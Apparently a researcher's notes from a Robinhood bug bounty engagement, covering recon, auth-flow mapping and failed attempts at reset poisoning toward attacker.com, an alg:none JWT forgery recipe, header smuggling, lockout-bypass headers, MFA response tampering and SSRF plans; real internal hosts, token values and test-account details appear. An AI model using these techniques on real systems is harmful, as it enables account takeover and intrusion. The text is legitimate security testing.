# Robinhood Bug Bounty Engagement Notes
**Platform:** HackerOne  
**Handle:** momosala  
**Period:** April – June 2026  
**Environment:** Kali Linux via WSL, Windows host, Burp Suite Community, Caido, curl, Python curl_cffi  
**Status:** Active — account incomplete, MFA chain untested, session chain blocked

---

## Table of Contents

1. [Engagement Overview](#1-engagement-overview)
2. [Infrastructure Recon](#2-infrastructure-recon)
3. [Authentication Flow Mapping](#3-authentication-flow-mapping)
4. [Password Reset Chain — Full Investigation](#4-password-reset-chain)
5. [JS Bundle Recon](#5-js-bundle-recon)
6. [Internal Infrastructure Discovery](#6-internal-infrastructure-discovery)
7. [Authorization Header Smuggling](#7-authorization-header-smuggling)
8. [postMessage Race Condition](#8-postmessage-race-condition)
9. [Pre-Auth Surface Testing](#9-pre-auth-surface-testing)
10. [Submitted Reports and Outcomes](#10-submitted-reports-and-outcomes)
11. [Dead Ends Reference](#11-dead-ends-reference)
12. [Live Items — Not Dead Ends](#12-live-items)
13. [Normalization Attacks — Theory and Application](#13-normalization-attacks)
14. [CVE and CWE Reference](#14-cve-and-cwe-reference)
15. [Methodology Lessons](#15-methodology-lessons)
16. [Pre-Report Gate Checklist](#16-pre-report-gate-checklist)

---

## 1. Engagement Overview

### Why Robinhood

Robinhood is a US-based fintech platform operating under HackerOne's bug bounty program. The program pays Critical bounties for findings on `*.rhinternal.net` and `*.robinhood.com`. The attack surface includes web, API, mobile, and internal infrastructure. The program requires **demonstrated impact** — not theoretical concerns — before paying bounties.

### Stack Identified

```
User → CloudFront (CDN/WAF)
     → Envoy proxy (confirmed via Server: envoy header)
     → sheriff-server (X-Envoy-Decorator-Operation: sheriff-server.sheriff.svc.cluster.local)
     → Backend microservices
```

The CloudFront layer enforces IP allowlisting for internal environments, strict WAF rules, and header validation. This became the primary blocker across multiple attack chains.

### Test Accounts Used

| Account | Origin | Status | Purpose |
|---|---|---|---|
| mosalam365@gmail.com | GB (UK) | Incomplete | Primary test account |
| mora.mosala@gmail.com | US | Incomplete | Secondary test account |

Both accounts were incomplete due to Robinhood's US-only policy and South African IP detection. This blocked all authenticated testing requiring full account access.

### Operational Security Incident

During testing, live credentials including username, plaintext password, and active Bearer/refresh tokens were shared in a Burp capture. Credentials were rotated immediately. **Always redact credentials before sharing captures.** Use `<redacted>` placeholders in all documentation.

---

## 2. Infrastructure Recon

### What Was Done and Why

Infrastructure recon establishes the attack perimeter before touching any endpoints. The goal is to understand what's publicly reachable, what's internal-only, and where the boundaries between environments exist. A mature target like Robinhood has invested in perimeter security — knowing exactly where that perimeter sits tells you where to focus effort.

### Subdomain Enumeration

Subdomains identified through passive enumeration and JS bundle analysis:

| Subdomain | Status | Notes |
|---|---|---|
| `admin.robinhood.com` | Live | mTLS protected — client cert required |
| `ai-realtime.robinhood.com` | Live | AI/agentic trading surface |
| `phabricator.robinhood.com` | Historical | Was pointing to internal IP |
| `staging-cdn.robinhood.com` | Live | Referenced in CSP headers |
| `www.dev.rhinternal.net` | **Live** | Public DNS, CloudFront 403 |
| `api.dev.rhinternal.net` | **Live** | Public DNS, CloudFront 403 |
| `www.apollo.rhinternal.net` | **Live** | Resolves to private IPs (10.x.x.x) |
| `fp.robinhood.net` | Live | Device fingerprinting endpoint |
| `applink.robinhood.com` | Live | Deep link handler, OAuth redirects |

### DNS Resolution Findings

```bash
nslookup www.dev.rhinternal.net
# → 18.173.227.228 (public IP, AWS CloudFront)

nslookup api.dev.rhinternal.net  
# → 18.154.55.132 (public IP, AWS CloudFront)

nslookup www.apollo.rhinternal.net
# → 10.4.131.25, 10.4.85.231, 10.4.113.30
# Private RFC 1918 addresses — VPN-only environment
```

The significance: `www.dev.rhinternal.net` and `api.dev.rhinternal.net` resolve to **public IPs** — meaning they are reachable from the internet, just blocked by CloudFront WAF rules. This is different from a completely internal-only host.

### TLS Certificate Confirmation

```bash
curl -v https://api.dev.rhinternal.net/
# Subject: CN=*.dev.rhinternal.net
# Issuer: Amazon RSA 2048 M01
# Valid: Dec 10 2025 – Jan 8 2027
```

A valid, Amazon-issued wildcard certificate is installed. This is a deliberately provisioned environment, not an abandoned test server. Certificate provisioning requires active maintenance — someone owns and maintains this environment.

### What to Look for Next Time

When you find a subdomain resolving to a public IP but returning 403, the questions to ask are:

- Does the 403 come from CloudFront or from the origin server? (Check `X-Cache: Error from cloudfront` — if present, CloudFront is blocking before the request reaches origin)
- Are there alternate subdomains on the same CloudFront distribution that might have weaker rules?
- Does the same IP respond differently to different Host headers?
- Is there a direct-to-origin URL (API Gateway, S3, EC2) that bypasses CloudFront entirely?

### Chaining Opportunity

If SSRF is found anywhere on `robinhood.com` or `api.robinhood.com`, the internal request would originate from a server IP that is on CloudFront's allowlist. The confirmed endpoint `api.dev.rhinternal.net/oauth2/token/` becomes the SSRF target. See Section 12 for the full activation chain.

---

## 3. Authentication Flow Mapping

### Why Map the Full Flow First

Before testing any authentication vulnerability, map every request in the complete flow. Missing one request means missing an injection point. The password reset chain had six distinct requests — testing only the form submission (as was initially done) wasted multiple sessions.

### Login Flow — POST /oauth2/token/

```
POST /oauth2/token/ HTTP/2
Host: api.robinhood.com
Content-Type: application/json

{
  "device_token": "da65a103-...",
  "client_id": "c82SH0WZOsabOXGP2sxqcj34FxkvfnWRZBKlBjFS",
  "grant_type": "password",
  "scope": "internal",
  "username": "...",
  "password": "...",
  "gr_key": "...",   ← Google reCAPTCHA key
  "gr_token": "...", ← Google reCAPTCHA token
  "request_id": "UUID",
  "create_read_only_secondary_token": true,
  "long_session": true,
  "expires_in": 86400
}
```

This is an OAuth2 Resource Owner Password Credentials (ROPC) grant — not the authorization code flow. This is important because:

- No `state` parameter exists → OAuth state CSRF does not apply
- No redirect URI → redirect URI manipulation does not apply
- CAPTCHA on every request → brute force is not feasible
- `device_token` is tracked server-side → session binding is enforced

### Token Types Issued

| Token | Type | Scope | Expiry | Header Used |
|---|---|---|---|---|
| `access_token` | ES256 JWT | internal | ~28 days | `Authorization: Bearer` |
| `read_only_secondary_access_token` | ES256 JWT | read | ~28 days | `Web-App-Secondary-Access-Token` |
| `refresh_token` | Opaque string | — | Long-lived | Body of refresh request |

### JWT Claims Observed in Access Token

```json
{
  "device_hash": "d7c6c580bec17519a0e668987e31c884",
  "exp": 1780502358,
  "iss": "https://api.robinhood.com",
  "level2_access": false,
  "ns": "RH",
  "options": false,
  "pos": "s",
  "scope": "internal",
  "service_records": [...],
  "token": "H63loC9giVc50b0c4NmL2BWkXUj9GB",
  "user_id": "a1b3eb1c-b698-4653-b96e-c71c84dd75cd",
  "user_origin": "GB"
}
```

### Claims Worth Testing

- `level2_access: false` — controls access to sensitive data. If this could be set to `true` via JWT manipulation, it would unlock restricted endpoints
- `pos: "s"` — secondary position. Primary position is `"p"`. Does changing this affect what endpoints respond?
- `scope: "internal"` vs `scope: "read"` — secondary token has read scope. Does the backend enforce this server-side or trust the claim?
- `user_origin: "GB"` — UK origin limits available features. US origin unlocks trading. What happens if this is changed?

### Password Reset Flow — Complete Map

Six requests constitute the full reset flow:

```
1. POST /challenge/create/forgot_password/ (api.robinhood.com)
   → {"challenge_required": false}  ← No CAPTCHA on reset initiation

2. POST /password_reset/request/ (api.robinhood.com)
   → {"email": "victim@email.com"}
   → Triggers reset email

3. Email arrives with link:
   GET /reset_password/?username=X&token=Y&email=Z (robinhood.com)
   → Page auto-submits hidden form

4. POST /reset_password_form (robinhood.com)
   → username=X&token=Y
   → Returns window.__RH__ = {"resetPassword": {"token": "Y", "username": "X"}}

5. POST /password_reset/ (api.robinhood.com)
   → {"password": "new", "token": "Y", "username": "X"}
   → {"detail": "Password successfully changed!"}

6. Token invalidated after use
   → Replay returns 400 Bad Request
```

The critical insight: **the email link construction happens at step 2**, not step 4. All Host header injection attempts on step 4 were targeting the wrong endpoint.

---

## 4. Password Reset Chain

### Theory — Password Reset Poisoning

Password reset poisoning (also called Host header injection on reset flows) works when the server uses the incoming `Host` or `X-Forwarded-Host` header to construct the reset link that gets emailed to the victim. If successful:

```
Attacker sends: POST /password_reset/request/
                X-Forwarded-Host: attacker.com

Server constructs: https://attacker.com/reset?token=VICTIM_TOKEN
Server emails: victim receives link to attacker.com

Victim clicks: token sent to attacker's server
Attacker uses: POST /password_reset/ with stolen token → ATO
```

This achieves ATO without ever accessing the victim's inbox. The token is the only authentication gate — anyone who has it can reset the password.

### Test 1 — Host Header Injection on /reset_password_form

**Request:**
```
POST /reset_password_form HTTP/2
Host: robinhood.com
X-Forwarded-Host: attacker.oast.fun
```

**Result:** HTTP/2 403 Forbidden from CloudFront

**Why it failed:** `POST /reset_password_form` does not send emails. It receives the token from the email link and renders the password change form. Even if Host header injection worked here, it would not redirect any email. The wrong endpoint was targeted.

**Lesson:** Always identify which endpoint **constructs** the email link vs which endpoint **receives** the token. These are different steps in the flow.

### Test 2 — X-Forwarded-Host on /password_reset/request/

**Request:**
```
POST /password_reset/request/ HTTP/2
Host: api.robinhood.com
X-Forwarded-Host: webhook.site/your-id
Content-Type: application/json

{"email": "test@gmail.com"}
```

**Result:** HTTP/2 200 OK — email sent. No callback received at webhook.site. Email link domain was `robinhood.com`.

**Why it failed:** The server hardcodes the reset link domain server-side. `X-Forwarded-Host` is stripped or ignored before the link is constructed. This is the correct mitigation.

### Test 3 — Canary Channel Discovery (Interesting Side Effect)

When `X-Forwarded-Host` was injected on `POST /reset_password_form`:

```javascript
window.releaseChannel = "canary"  // instead of "production"
```

The injection caused routing to the canary release channel. This means the header is being read and used for routing decisions, even though it's not being used to construct the email link. This is worth documenting — the server is not simply ignoring the header.

### Test 4 — Token Reuse

**Request:** Replay `POST /password_reset/` with previously used token

**Result:**
```json
HTTP/2 400 Bad Request
{"detail": "There was some issue with changing your password. Please request another password reset link to try again."}
```

**Why it failed:** Tokens are single-use and invalidated immediately after successful use. This is correct behavior and expected on a mature platform.

### Test 5 — window.__RH__ Token Exposure

The response to `POST /reset_password_form` contained:

```javascript
window.__RH__ = {
  "resetPassword": {
    "token": "d8xawz-b90f34f91af8957d5b41368aba9c1366",
    "username": "mosalam0749104392655"
  }
}
```

**Report submitted:** CWE-200 information disclosure  
**Result:** Closed as duplicate of #3401843

**Why this matters even as a duplicate:** The token being in `window.__RH__` means any XSS on `robinhood.com` could extract it. The chain would be: XSS → read `window.__RH__.resetPassword.token` → call `POST /password_reset/` → ATO. Without an XSS to chain to, this is informational.

### Chain Opportunity — If XSS is Found

```
Find XSS on robinhood.com
    ↓
Victim visits page with XSS payload
    ↓
Attacker has previously triggered password reset for victim
(reset link not yet clicked by victim — token still valid)
    ↓
XSS reads window.__RH__.resetPassword.token
    ↓
XSS exfiltrates token to attacker
    ↓
POST /password_reset/ with stolen token → ATO
```

This chain requires two vulnerabilities to work simultaneously. Park it — if XSS is ever found on robinhood.com, revisit immediately.

### Password Reset — Final Status

**All vectors closed. Do not revisit.**

| Vector | Result |
|---|---|
| Host header on form endpoint | Wrong endpoint — CloudFront 403 |
| X-Forwarded-Host on email trigger | Hardcoded domain — ignored |
| Token reuse | Single-use — 400 Bad Request |
| window.__RH__ exposure | Duplicate #3401843 |
| Referrer policy leakage | `Referrer-Policy: no-referrer` — mitigated |

---

## 5. JS Bundle Recon

### Why Analyze JS Bundles

Production JavaScript bundles are compiled from source code that developers wrote for internal use. Comments, function names, internal URLs, environment variables, and configuration values often survive the minification process. This is one of the highest-value passive recon techniques because it reveals attack surface that is not visible from HTTP traffic alone.

### Bundles Downloaded

```
cdn.robinhood.com/assets/generated_assets/webapp/App-fd316458481043132e33.js
cdn.robinhood.com/assets/generated_assets/webapp/Vendor-04fa40052a3bf6694a80.js
cdn.robinhood.com/assets/generated_assets/webapp/Volatile-3c477ec5a03f3bcfeb01.js
cdn.robinhood.com/assets/generated_assets/webapp/runtime-f05ead489107eea0a02d.js
```

### Commands Used

```bash
# Download
curl -o app.js https://cdn.robinhood.com/assets/generated_assets/webapp/App-fd316458481043132e33.js
curl -o vendor.js https://cdn.robinhood.com/assets/generated_assets/webapp/Vendor-04fa40052a3bf6694a80.js

# Find internal URLs
grep -oiE 'https?://[a-zA-Z0-9._/-]+' app.js | grep -v 'cdn\|robinhood\.com/assets' | sort -u

# Find internal domains
grep -oiE '[a-z0-9._-]+\.rhinternal\.net' vendor.js | sort -u

# Find auth-related strings
grep -oiE '[a-zA-Z0-9_-]{20,}' app.js | grep -iE 'secret|key|token|auth' | sort -u

# Find staging references
grep -oiE '[a-z0-9_-]*staging[a-z0-9_-]*' app.js | sort -u

# Find S3 buckets
grep -oiE '[a-z0-9-]+\.s3[a-z0-9.-]*\.amazonaws\.com' app.js | sort -u

# Find internal/admin paths
grep -oiE '"(/[a-z0-9_/-]{3,})"' app.js | grep -iE 'admin|internal|debug|staff|manage' | sort -u
```

### Key Findings from Bundle Analysis

**Finding 1 — Environment switching logic:**
```javascript
case s.ez.PRODUCTION: return c.qc.Production;
case s.ez.STAGING:    return c.qc.Staging;
case s.ez.DEVELOPMENT: return c.qc.Development;
case s.ez.APOLLO:     return c.qc.Apollo;
```

Four environments confirmed: Production, Staging, Development, Apollo. Apollo is an internal environment name not publicly documented.

**Finding 2 — Apollo URL construction:**
```javascript
function makeApolloURL(ut) {
  return ut ? `https://api--${ut}.apollo.rhinternal.net` : ""
}
```

Internal service URLs follow the pattern `https://api--{service}.apollo.rhinternal.net`. The `{service}` value comes from the `apollo_namespace` cookie, which is named explicitly in the bundle. If you can control the `apollo_namespace` cookie value, you control which internal service endpoint is targeted.

**Finding 3 — Dangerous cookie domain function:**
```javascript
function getShareableCookieDomain_Dangerous_IUnderstandTheSecurityRisks() {
  if ("www.dev.rhinternal.net" === o) return ".dev.rhinternal.net"
}
```

The function name itself is a developer warning. Cookie domain is set to `.dev.rhinternal.net` (note the leading dot — this means ALL subdomains) when running in the dev environment. This means Bearer tokens and session cookies are shared across every subdomain of `dev.rhinternal.net`.

**Finding 4 — TrueLayer integration:**
```javascript
const f = m.Pp ? "https://payment.truelayer.com"
               : "https://payment.truelayer-sandbox.com"
const S = "truelayer_payment_success"

const messageHandler = o => {
  o.origin === window.location.origin &&
  o.data === S &&
  (null == a || a.close())
}
window.addEventListener("message", messageHandler)
```

The origin check is synchronous — not vulnerable to the race condition technique. The action (closing a popup) is benign. However, the sandbox URL is used in non-production environments and the redirect URI is constructed from `window.location.origin` in sandbox mode — potentially controllable.

**Finding 5 — Agentic trading OAuth:**
```
o[o.AGENTIC_TRADING_OAUTH_AUTHORIZE=1534] = "AGENTIC_TRADING_OAUTH_AUTHORIZE"
```

This is a page route number for an AI/agentic trading OAuth flow. The actual OAuth endpoint is the standard `/oauth2/authorize/`. This surface is untested and worth investigating with a complete account.

**Finding 6 — Internal admin paths:**
```
"/documents/edocs_v2/managed/"
"/user/cash_management_upgrade/"
```

Authenticated endpoints that require a complete account to test.

**Finding 7 — isAllowedAuthenticatedHostName function:**
```javascript
matchesHostNameOrSubdomain(a, [
  "rhapollo.net",
  "rhinternal.net",
  "internal.x1.co"
])
```

Authentication tokens are permitted to be sent to these three internal domains. This is the bearer token routing allowlist. If you can make a request to any of these domains from within the application context, the Bearer token will be attached automatically.

### What to Look for in Bundles on Future Programs

When analyzing JS bundles, prioritize finding:

1. Internal domain names and IP addresses
2. API endpoint paths not visible in traffic
3. Environment names and switching logic
4. Cookie names and their purposes
5. Feature flag names (often reveal unreleased features)
6. Error messages that reveal internal logic
7. Hardcoded credentials or API keys
8. OAuth client IDs and redirect URIs
9. Third-party service integrations (each is an attack surface)
10. Function names with security-relevant words: `auth`, `token`, `validate`, `bypass`, `admin`, `internal`, `secret`

---

## 6. Internal Infrastructure Discovery

### What Was Found

`*.rhinternal.net` is explicitly listed as **in scope and Critical eligible** in Robinhood's HackerOne program policy.

| Host | IP | Response | Certificate |
|---|---|---|---|
| `www.dev.rhinternal.net` | 18.173.227.228 | 403 CloudFront | `*.dev.rhinternal.net` valid |
| `api.dev.rhinternal.net` | 18.154.55.132 | 403 CloudFront | `*.dev.rhinternal.net` valid |
| `www.apollo.rhinternal.net` | 10.4.131.25, 10.4.85.231, 10.4.113.30 | Timeout | VPN-only |

### Bypass Attempts on api.dev.rhinternal.net

All bypass attempts returned 403 from CloudFront:

```bash
# Direct IP with Host header
curl -v "https://18.154.55.132/" --insecure -H "Host: api.dev.rhinternal.net"
# Result: 403 CloudFront

# X-Forwarded-For spoofing
curl -v "https://api.dev.rhinternal.net/" -H "X-Forwarded-For: 10.0.0.1"
# Result: 403 CloudFront

# HTTP/1.1 instead of HTTP/2
curl --http1.1 "https://api.dev.rhinternal.net/"
# Result: 403 CloudFront

# Internal origin header
curl "https://api.dev.rhinternal.net/" -H "Origin: https://www.dev.rhinternal.net"
# Result: 403 CloudFront

# Authenticated request with valid Bearer token
curl "https://api.dev.rhinternal.net/user/" -H "Authorization: Bearer VALID_TOKEN"
# Result: 403 CloudFront
```

**Conclusion:** IP allowlisting at the CloudFront distribution level. External IPs are blocked regardless of headers, authentication, or protocol. The only bypass path is SSRF from an internal server or a separate CloudFront misconfiguration.

### Why This Finding Was Not Submitted

HackerOne's AI review flagged it as Category 7 — information disclosure without demonstrated exploitation. Without bypassing the 403, the finding is reconnaissance intelligence, not a security vulnerability. The program requires demonstrable impact.

### Activation Conditions — When to Revisit

**Condition 1 — SSRF discovered:**
```
Any endpoint on robinhood.com or api.robinhood.com
that makes server-side HTTP requests and accepts
a user-controlled URL parameter.

Test payload: https://api.dev.rhinternal.net/user/
Expected result: Server fetches internal endpoint
using its own IP (on allowlist) → 200 response
→ Chain to authenticated access of dev environment
```

**Condition 2 — CloudFront WAF bypass:**
```
Techniques to test:
- HTTP request smuggling (CL.TE or TE.CL)
- CloudFront distribution mismatch (421 error observed once)
- Alternate origin discovery via certificate transparency
- S3 origin bucket direct access
```

**Condition 3 — apollo_namespace cookie control:**
```
If session can be established on dev.rhinternal.net,
setting apollo_namespace cookie controls which
internal microservice is targeted:
https://api--{cookie_value}.apollo.rhinternal.net
```

---

## 7. Authorization Header Smuggling

### Theory — Dual Authorization Header Attack

This technique exploits architectures where multiple layers process the same request but each reads a different authorization header. If middleware validates the primary `Authorization` header while the backend reads a secondary header, an attacker can pass validation with a legitimate token while supplying a forged token to the backend.

```
Attacker sends:
  Authorization: Bearer REAL_LOW_PRIV_TOKEN    ← middleware validates this
  Web-App-Secondary-Access-Token: FORGED_ADMIN_JWT  ← backend reads this

Result: middleware approves (real token valid)
        backend grants elevated access (forged claims)
```

### Why Robinhood Was a Candidate

Three reasons made this worth testing:

1. Envoy + sheriff-server architecture — multiple processing layers
2. Dual token system already exists (`Web-App-Secondary-Access-Token` header is real)
3. `level2_access: false` claim on account — if backend reads secondary token's claims without verifying signature, flipping this to `true` unlocks restricted data

### Building the alg:none Token

```bash
# Encode header
HEADER=$(echo -n '{"alg":"none","kid":"2","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')

# Encode payload with elevated claims
PAYLOAD=$(echo -n '{
  "level2_access": true,
  "options": true,
  "pos": "p",
  "scope": "internal",
  "user_id": "a1b3eb1c-b698-4653-b96e-c71c84dd75cd",
  "user_origin": "GB"
}' | base64 -w0 | tr '+/' '-_' | tr -d '=')

# Combine — note trailing dot (empty signature)
echo "${HEADER}.${PAYLOAD}."
```

### Tests Performed

**Variant 1 — Double Authorization header (alg:none first):**
```
Authorization: Bearer ALG_NONE_FORGED_TOKEN
Authorization: Bearer REAL_VALID_TOKEN
→ 401 jwt_invalid — primary header strictly validated
```

**Variant 2 — Real primary, forged secondary:**
```
Authorization: Bearer REAL_VALID_TOKEN
Web-App-Secondary-Access-Token: ALG_NONE_WITH_LEVEL2_TRUE
→ 200 OK — but identical to baseline (secondary ignored)
```

**Variant 3 — Reversed (forged primary, real secondary):**
```
Authorization: Bearer ALG_NONE_FORGED_TOKEN
Web-App-Secondary-Access-Token: REAL_VALID_TOKEN
→ 401 jwt_invalid — primary validated immediately
```

**Variant 4 — Secondary token alone, no primary:**
```
Web-App-Secondary-Access-Token: REAL_SECONDARY_TOKEN
→ 404 Not found — not authenticated without primary
```

**Variant 5 — Comma-separated in single header:**
```
Authorization: Bearer REAL_TOKEN, Bearer FORGED_TOKEN
→ 401 jwt_invalid
```

### Conclusion

The primary `Authorization` header requires valid ES256 signature — alg:none is rejected immediately. The `Web-App-Secondary-Access-Token` header is processed but its claims are not used for authorization decisions. The backend uses only the primary token's claims. The secondary token likely serves a different purpose (read-only API access for certain client flows) rather than as an alternative auth path.

**This technique is closed on Robinhood.** Architecture validates correctly across all layers.

### What Would Make This Work Elsewhere

On a less mature target, look for:

- Custom headers that are not the standard `Authorization` header
- Proxy/gateway configurations that pass headers without validation
- Endpoints that explicitly document a secondary auth mechanism
- Services that accept multiple token formats (`Bearer`, `Token`, `JWT`, `Basic`)
- Middleware that checks one header, backend that reads a different one

---

## 8. postMessage Race Condition

### Theory — postMessage Origin Race Condition

This attack targets applications that use `window.postMessage()` for cross-origin communication where the origin check happens asynchronously. The gap between when the check starts and when the result is used creates a race window.

```javascript
// Vulnerable pattern
window.addEventListener('message', async (event) => {
  let trustedOrigin = event.origin  // evil.com stored here

  // Async check — takes time
  const isValid = await checkWithServer(event.origin)

  // Race: by this point, trustedOrigin has been overwritten
  if (trustedOrigin === 'https://trusted.com') {  // now reads trusted.com
    processData(event.data)  // executes with evil.com's payload
  }
})
```

### Why Robinhood Was a Candidate

The JS bundle revealed multiple postMessage handlers for TrueLayer payments, Plaid OAuth, and Stripe. Each uses cross-origin communication for payment callbacks — high-value targets if exploitable.

### Code Found in Bundle

```javascript
// TrueLayer messageHandler
const messageHandler = o => {
  o.origin === window.location.origin &&  // synchronous check
  o.data === S &&                          // S = "truelayer_payment_success"
  (null == a || a.close())               // action: close popup
}
window.addEventListener("message", messageHandler)

// BroadcastChannel handler
async handleMessages(o) {
  const {data: a, isTrusted: l} = o
  if (!l) return  // isTrusted check — cannot be spoofed
  // process action
}
```

### Why It Doesn't Work on Robinhood

**Protection 1 — Synchronous origin check:** The TrueLayer handler checks `o.origin === window.location.origin` inline, not after an await. No race window exists.

**Protection 2 — isTrusted property:** The BroadcastChannel handler checks `event.isTrusted`. This property is set by the browser and cannot be set to `true` by JavaScript. Programmatically dispatched events always have `isTrusted: false`.

**Protection 3 — Limited action on match:** Even if origin check were bypassed, the only action is `a.close()` — closing the TrueLayer popup. No payment data is processed in this specific handler.

**Protection 4 — UK bank account required:** To trigger the actual TrueLayer payment flow, a UK bank account must be linked. Without it, the payment flow never initiates and the handler never fires.

### Test Attempted

```html
<script>
const popup = window.open('https://robinhood.com/login/', 'rh_popup', 'width=800,height=600')
setTimeout(() => {
  popup.postMessage('truelayer_payment_success', 'https://robinhood.com')
}, 3000)
window.addEventListener('message', (e) => {
  console.log('Received:', e.origin, e.data)
})
</script>
```

**Result:** Only browser extension (Wappalyzer) postMessages received. No response from Robinhood popup. X-Frame-Options: SAMEORIGIN prevents iframe embedding.

### What Would Make This Work Elsewhere

Look for:

- `await` or `.then()` between event.origin storage and the check
- `setTimeout` or `setInterval` creating a delay between check and use
- Handler that processes financial data rather than just closing a window
- Applications without `isTrusted` validation
- Handlers that use a stored origin variable rather than `event.origin` directly

---

## 9. Pre-Auth Surface Testing

### Username Enumeration via Timing

**Hypothesis:** Different response times for valid vs invalid usernames reveal account existence.

**Test:** Compare response time for valid username vs random string.

**Result:** Closed as Informative. Response time delta confirmed but program considers this non-exploitable without a downstream attack (brute force blocked by lockout and CAPTCHA).

**Lesson:** Timing-based enumeration needs a downstream attack to be reportable. Enumeration alone = informative.

### Account Lockout and Bypass

**Test:** Send multiple failed login attempts, observe lockout behavior.

**Result:** Account locked at 14 failed attempts. `X-Forwarded-For` header injection had no effect on lockout — server uses device fingerprint and session context, not IP address alone.

**Why X-Forwarded-For didn't work:** The lockout is tied to `device_token` in the request body, not to source IP. Changing the IP via header manipulation doesn't change the device identity.

### Lockout Bypass Techniques That Could Work on Other Targets

```
1. X-Forwarded-For rotation (failed here — device token used)
2. X-Real-IP header
3. True-Client-IP header
4. CF-Connecting-IP header
5. Rotate device_token value (if server doesn't validate format)
6. Null byte in username: admin%00 (may bypass lockout counter)
7. Case variation: Admin, ADMIN, aDmIn (different counter buckets)
```

### Error Message Enumeration (CWE-204)

**Hypothesis:** Different error messages for valid vs invalid accounts.

**Test:** Submit invalid username vs valid username with wrong password — compare messages.

**Report submitted:** CWE-204  
**Result:** Closed as Informative

**Lesson:** CWE-204 without a downstream exploit (brute force, targeted phishing) is informational on mature programs. The program's threshold requires demonstrated exploitation potential.

### Credential Stuffing Feasibility

Not formally tested. CAPTCHA on every login request makes automated credential stuffing infeasible. The `gr_token` field must be a valid, fresh reCAPTCHA token. Solving CAPTCHA at scale requires paid services or ML-based solvers — outside scope of research testing.

---

## 10. Submitted Reports and Outcomes

### Report 1 — CWE-521 Weak Password Policy

**Finding:** Passwords consisting entirely of lowercase letters without special characters are accepted server-side at registration.

**Endpoint:** `/api/v1/password_change/` (registration flow)

**Response from triage:**
> The original report was evaluated and closed, indicating that this program treats weak password complexity findings as informative hardening suggestions rather than security vulnerabilities without demonstrated account compromise.

**Why it was closed:** No exploitation demonstrated. A weak password policy alone doesn't show account takeover — it requires a successful brute force or credential stuffing attack to complete the chain. The CAPTCHA prevents brute force.

**What would have made this reportable:** A demonstrated brute force attack against a real account using the weak password policy, showing the policy materially increases attack success rate.

### Report 2 — CWE-639 IDOR on /inbox/notifications/badge

**Finding:** The `userUuid` parameter in `/inbox/notifications/badge?userUuid=X` accepts any UUID and returns badge state for that user without authorization validation.

**Evidence:** Account A's Bearer token + Account B's UUID → returns Account B's badge count.

**Response from triage:**
> This issue has been previously reported and assessed in report #3544794. The original report was evaluated and closed as Informative.

**Escalation attempt:** Submitted follow-up demonstrating higher impact via the `/threads` endpoint, showing conversation content could be accessed — not just badge counts.

**Outcome:** Still closed. Program assessed the entire notifications IDOR surface as Informative.

**Lesson:** When a duplicate is closed, escalation requires a materially different endpoint or impact — not a variation of the same root cause. The CWE-639 on notifications was assessed as low-sensitivity data, and the program agreed with the original assessment.

### What Would Have Made CWE-639 Reportable

```
Path not taken:
Find IDOR on a high-sensitivity endpoint:
- /portfolios/{userUuid}  → portfolio holdings
- /orders/{userUuid}      → trade history
- /user/{userUuid}/bank   → bank account details
- /transfers/{userUuid}   → transfer history

These endpoints expose financial PII that has
clear harm to the victim. Badge counts do not.
```

---

## 11. Dead Ends Reference

These surfaces are fully tested and closed. Do not revisit on Robinhood.

### Password Reset Poisoning — Closed
- CloudFront blocks Host header injection at perimeter
- Server hardcodes reset link domain regardless of headers
- Token is single-use, invalidated immediately

### Token Exposure in window.__RH__ — Closed (Duplicate)
- Duplicate of #3401843
- Submitted and rejected — same endpoint, same root cause

### IDOR on /inbox/notifications/badge — Closed (Duplicate)
- Duplicate of #3544794
- Escalation to /threads endpoint still closed as same root cause

### Username Enumeration — Closed (Informative)
- Via error messages: different messages, closed informative
- Via timing: timing delta confirmed, closed informative
- Via reset flow: email response timing, closed informative

### Lockout Bypass via X-Forwarded-For — Closed
- Lockout is device-token based, not IP based
- X-Forwarded-For has no effect

### OAuth State CSRF — Not Applicable
- Robinhood uses ROPC grant, not authorization code flow
- No state parameter exists in the login flow

### Authorization Header Smuggling — Closed
- Primary Authorization header: ES256, strictly validated
- Secondary Web-App-Secondary-Access-Token: claims ignored by backend
- alg:none rejected immediately on primary header
- Comma-separated values rejected

### postMessage Race Condition — Closed
- TrueLayer handler: synchronous origin check, no race window
- BroadcastChannel handler: isTrusted enforced, cannot spoof
- UK bank account required to trigger payment flow anyway

### Direct-to-Origin CloudFront Bypass — Closed
- IP allowlist enforced regardless of headers, protocol, or auth
- HTTP/1.1 and HTTP/2 both blocked
- Internal Origin header makes no difference

### apollo.rhinternal.net — Internal Only
- Resolves to RFC 1918 private IPs (10.x.x.x)
- VPN-only, not reachable from internet
- Pattern documented for SSRF activation

---

## 12. Live Items

These items are not dead ends — they are blocked by specific conditions.

### Requires Complete Account

| Item | Why Blocked | What to Test |
|---|---|---|
| 90-day session token business logic | No trading access | Can token execute trades without re-auth? |
| Device removal session invalidation | No device management | Does removing device revoke remember-me? |
| Step-up auth bypass on sensitive actions | No sensitive actions available | Can old session bypass MFA on wire transfer? |
| Authenticated endpoints on api.dev.rhinternal.net | 403 regardless of auth | With internal IP: does auth token work? |
| Agentic trading OAuth flow | No complete account | State parameter? PKCE downgrade? |

### Requires UK Bank Account

| Item | Why Blocked | What to Test |
|---|---|---|
| TrueLayer payment postMessage flow | Payment flow never initiates | Does server-side make callback to redirect_uri? |
| Open banking redirect URI manipulation | No UK bank linked | Is redirect_uri validated server-side? |

### MFA Chain — Deliberately Skipped

All MFA items from the original tracker are **untested and open**. These are marked Critical on the HackerOne tracker:

| Test | WSTG Reference | Priority |
|---|---|---|
| MFA response manipulation | WSTG-ATHN-06 | Critical — test first |
| OTP brute force / rate limit | WSTG-ATHN-06 | Critical |
| OTP reuse / replay attack | WSTG-ATHN-08 | High |
| MFA step skip via direct navigation | WSTG-ATHN-06 | Critical |
| MFA not enforced on all paths (OAuth, API) | WSTG-ATHN-06 | Critical |
| New device login email linkability | WSTG-INFO | Medium |
| Device removal doesn't invalidate sessions | WSTG-SESS | High |

**How to test MFA response manipulation:**
```
1. Log in with MFA-enabled account
2. Submit wrong OTP code
3. Intercept the response in Burp
4. Modify response:
   - Change {"mfa_required": true} to {"mfa_required": false}
   - Change HTTP 401 to 200
   - Change {"detail": "Invalid code"} to success response body
5. Forward modified response
6. Does session get granted without valid OTP?
```

### SSRF Activation Chain — Parked

If SSRF is found anywhere on Robinhood:

```
Step 1: Confirm SSRF reaches external server
        payload: https://webhook.site/your-id

Step 2: Test AWS metadata endpoint
